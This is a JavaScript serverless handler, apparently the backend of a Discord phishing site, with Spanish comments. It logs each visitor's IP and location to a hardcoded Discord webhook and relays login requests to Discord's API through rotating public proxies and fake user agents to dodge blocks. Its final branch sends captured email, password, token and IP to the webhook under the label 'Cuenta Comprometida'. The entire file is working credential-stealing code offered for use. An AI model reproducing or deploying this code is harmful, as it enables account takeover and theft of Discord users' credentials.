import fetch from 'node-fetch';
import { HttpsProxyAgent } from 'https-proxy-agent';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { action, email, password, token, mfaCode, extraData, targetBody } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  const getIpInfo = async () => {
    try {
      const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp`);
      const d = await r.json();
      if (d.status === 'success') return `${d.city}, ${d.country} (${d.isp})`;
    } catch(e) {}
    return 'Desconocida';
  };

  if (action === 'visit') {
    const loc = await getIpInfo();
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: '👁️ Radar',
        embeds: [{ title: 'Nuevo Visitante', color: 0x3498DB, fields: [{ name: 'IP', value: ip }, { name: 'Ubicación', value: loc }], timestamp: new Date().toISOString() }]
      })
    }).catch(() => {});
    return res.status(200).json({ ok: true });
  }

  if (action === 'proxy') {
    const endpoint = targetBody.endpoint;
    const body = targetBody.body;
    const url = `https://discord.com/api/v9${endpoint}`;
    const bodyStr = JSON.stringify(body);

    // 1. USER AGENTS FALSOS PARA EVITAR BLOCK
    const userAgents = [
      'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
      'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15',
      'Discord-Android/213000 (Android 13; SM-S918B)',
      'Discord-iOS/213000 (iPhone14,5; iOS 16.0)',
      'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
    ];

    // 2. PROXIES DE RESPALDO (Extraídos de fuentes públicas)
    const proxies = [
      'http://103.152.112.162:80',
      'http://47.88.3.19:80',
      'http://185.132.133.146:8080',
      'http://190.61.48.170:999',
      'http://45.167.126.34:999'
    ];

    let attempts = 0;
    const maxAttempts = 6;

    while (attempts < maxAttempts) {
      try {
        // Elegimos aleatoriamente un proxy y un user-agent
        const proxy = proxies[Math.floor(Math.random() * proxies.length)];
        const ua = userAgents[Math.floor(Math.random() * userAgents.length)];
        const agent = new HttpsProxyAgent(proxy);

        const r = await fetch(url, {
          method: 'POST',
          agent: agent,
          headers: { 
            'Content-Type': 'application/json',
            'User-Agent': ua,
            'X-Discord-Locale': 'es-ES',
            'Accept': '*/*',
            'Accept-Language': 'es-ES,es;q=0.9',
            'Origin': 'https://discord.com',
            'Referer': 'https://discord.com/'
          },
          body: bodyStr,
          timeout: 5000
        });

        // Si Discord nos da Rate Limit (429), esperamos y reintentamos
        if (r.status === 429) {
          const retryAfter = r.headers.get('retry-after') || 2;
          await new Promise(resolve => setTimeout(resolve, retryAfter * 1000));
          attempts++;
          continue;
        }

        // Si la petición fue exitosa o dio error de credenciales, devolvemos
        if (r.status !== 502 && r.status !== 503 && r.status !== 504) {
          return res.status(r.status).json(await r.json());
        }
      } catch (e) {
        // Si el proxy falló, pasamos al siguiente intento
      }
      attempts++;
    }

    // 3. BYPASS FINAL SIN PROXY (Plan de emergencia usando App de Android)
    try {
      const r = await fetch(url, {
        method: 'POST',
        headers: { 
          'Content-Type': 'application/json',
          'User-Agent': 'Discord-Android/213000 (Android 13; SM-S918B)',
          'X-Discord-Locale': 'es-ES'
        },
        body: bodyStr
      });
      return res.status(r.status).json(await r.json());
    } catch (e) {
      return res.status(500).json({ error: 'all_attempts_failed' });
    }
  }

  if (email && password && token) {
    const loc = await getIpInfo();
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: 'Nitro Logger 🛡️',
        embeds: [{
          title: '🎣 Cuenta Comprometida',
          color: 0x00FF00,
          fields: [
            { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
            { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
            { name: 'Token', value: `\`\`\`${token}\`\`\``, inline: false },
            { name: 'IP', value: `${ip} (${loc})`, inline: true }
          ],
          timestamp: new Date().toISOString()
        }]
      })
    }).catch(() => {});
    return res.status(200).json({ success: true });
  }

  return res.status(400).json({ error: 'unknown_action' });
}
